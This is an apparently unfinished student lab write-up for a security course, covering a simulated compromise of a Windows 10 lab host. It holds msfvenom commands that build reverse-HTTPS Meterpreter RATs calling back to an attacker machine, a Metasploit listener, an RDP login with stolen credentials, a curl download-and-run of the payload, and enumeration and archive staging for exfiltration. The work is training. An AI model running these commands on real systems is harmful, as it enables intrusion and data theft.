# SEC335 Lab: Post-Exploitation and Local Privilege Escalation Operations

**Tester:** Bran  
**Date:** [DATE]  
**Target Host:** `windows` (`10.0.17.62`)  
**Attacker Host:** `Kali` (`10.0.17.44`)  
**Objective:** Simulate initial access, enumeration, data exfiltration, and local privilege escalation against a Windows 10 target while documenting the techniques used throughout the attack.

---

# 1. Executive Summary

> **Complete after the remaining phases are documented so the final privilege escalation method, vulnerability, and recommendations are accurate.**

---

# 2. Phase 0 — RAT Development

**Objective:** Create two Meterpreter `reverse_https` RATs using ports above `12000` and configure a listener for the Phase 1 attack.

## 2.1 Payload Generation

Two `reverse_https` Meterpreter payloads were generated with `msfvenom`, each using a different listening port.

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.44 LPORT=12001 -f exe -o payload12001.exe

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.44 LPORT=12002 -f exe -o payload12002.exe
```

Both payloads connect back to the Kali system at `10.0.17.44`. Ports `12001` and `12002` were selected because the lab required ports of `12000` or higher.

> **Screenshot:** Payload generation screenshot

---

## 2.2 Listener Configuration

A Metasploit multi-handler was configured for the first payload.

```text
msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.44
set LPORT 12001
exploit -j
```

The handler was started as a background job and waited for the reverse HTTPS connection from the Windows target.

> **Screenshot:** `Listener1.png`

---

## 2.3 Parameter Justifications

| Parameter | Value | Justification |
|---|---|---|
| Payload Module | `reverse_https` | Uses HTTPS for the Meterpreter connection rather than a basic raw TCP connection. |
| LHOST | `10.0.17.44` | IP address of the Kali attacker/C2 host receiving the reverse connection. |
| LPORT — RAT 1 | `12001` | Meets the requirement to use a listening port of at least `12000`. |
| LPORT — RAT 2 | `12002` | Provides a separate port for the second payload while still meeting the port requirement. |

---

# 3. Phase 1 — Initial Access and Payload Deployment

**Access Vector Used:** Option B — Darknet Credential Simulation

## 3.1 Vector Description and Premise

This phase simulated a scenario where the credentials for `champuser` were obtained from a third-party credential breach or darknet source. The stolen credentials were then used to authenticate directly to the Windows workstation through RDP.

Once authenticated, the RAT was downloaded from the Kali C2 server through the command line and executed on the target. This established the initial Meterpreter foothold as the standard user `champuser`.

---

## 3.2 Deployment

### RDP Authentication

The compromised `champuser` credentials were used to authenticate to the Windows target at `10.0.17.62`.

```bash
xfreerdp3 /u:champuser /p:<CHAMPUSER_PASSWORD> /v:10.0.17.62 /cert:ignore
```

> **Screenshot:** `RDP.png`

### Payload Download

After authentication, the payload was downloaded from the Kali host at `10.0.17.44` using `curl.exe`.

```cmd
curl.exe -o C:\Users\champuser\Downloads\payload12001.exe http://10.0.17.44:8000/payload12001.exe
```

> **Screenshot:** `payload-downloads.png`

### Payload Execution

The downloaded RAT was then executed through the command line.

```cmd
C:\Users\champuser\Downloads\payload12001.exe
```

Executing the payload caused the Windows host to connect back to the Metasploit listener running on `Kali`.

---

## 3.3 Session Established on C2

After the payload executed, the Metasploit `sessions` output showed an active Meterpreter session between `Kali` and the Windows target.

> **Screenshot:** `meterpreter_session_established.png`

### Session Field Breakdown

| Field | Meaning |
|---|---|
| ID | Unique number assigned to the active session. |
| Name | Optional name assigned to the session. |
| Type | Identifies the session type and target platform. |
| Information | Displays identifying information about the compromised session. |
| Connection | Shows the connection between the Kali C2 host and the Windows target. |

The session confirmed communication between `Kali` at `10.0.17.44` and `windows` at `10.0.17.62`.

---

## 3.4 Foothold Verification

The `getuid` command was used inside Meterpreter to verify that the session was running as the required standard user.

```text
getuid
```

Expected session identity:

```text
windows\champuser
```

This confirmed that the initial foothold was established as `champuser` and that privilege escalation had not yet occurred.


# 4. Phase 2 — Host Enumeration and Data Staging

## 4.1 Meterpreter Module Results

Several Meterpreter commands and modules were used to collect information about the Windows target.

| Module | Command | Key Findings |
|---|---|---|
| `sysinfo` | `sysinfo` | Collected the operating system version, build, architecture, and domain information. |
| `getuid` | `getuid` | Confirmed the current session was running under the `champuser` account. |
| `getprivs` | `getprivs` | Displayed the Windows privileges available to the current user token. |
| `ps` | `ps` | Listed active processes and provided information about running applications and services. |
| `checkvm` | `run post/windows/gather/checkvm` | Checked whether the target system was running inside a virtual machine. |
| `local_exploit_suggester` | `use post/multi/recon/local_exploit_suggester; set SESSION 1; run` | Identified possible local privilege escalation exploits that could apply to the target. |

> **Screenshot:** Meterpreter enumeration command output

---

## 4.2 Custom Enumeration Script

A custom enumeration script was also used to gather additional information from the Windows system. The script ran a series of native Windows commands and saved the results into separate text files inside `C:\temp`.

The collected information included the current user and privileges, running processes, active network connections, services, local users and groups, administrators, network configuration, firewall settings, ARP entries, SMB sessions, and general system information.

```cmd
whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\02_running_processes.txt 2>&1

netstat -ano > C:\temp\03_network_connections.txt 2>&1

sc.exe query > C:\temp\04_running_services.txt 2>&1

net.exe user > C:\temp\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1

ipconfig /all > C:\temp\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1

arp -a > C:\temp\10_arp_table.txt 2>&1

net.exe session > C:\temp\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\12_system_information.txt 2>&1
```

The script was saved as a PowerShell file and executed on the Windows target.

```powershell
powershell C:\Users\champuser\Downloads\recon.ps1
```

The resulting text files were later used as the data set for compression and staging.

> **Screenshot:** `enumeration_script.png`

---

## 4.3 Data Compression / Staging

The enumeration output was compressed into a single archive using **7-Zip**. This made the collected information easier to stage for the exfiltration phase.

```cmd
"C:\Program Files\7-Zip\7z.exe" a C:\temp\enumCampaign.7z C:\temp\*.txt
```

The archive contained the 12 text files generated by the enumeration script.

> **Screenshot:** `output_folder.png`

The completed archive was then left in `C:\temp` and prepared for exfiltration during the next phase.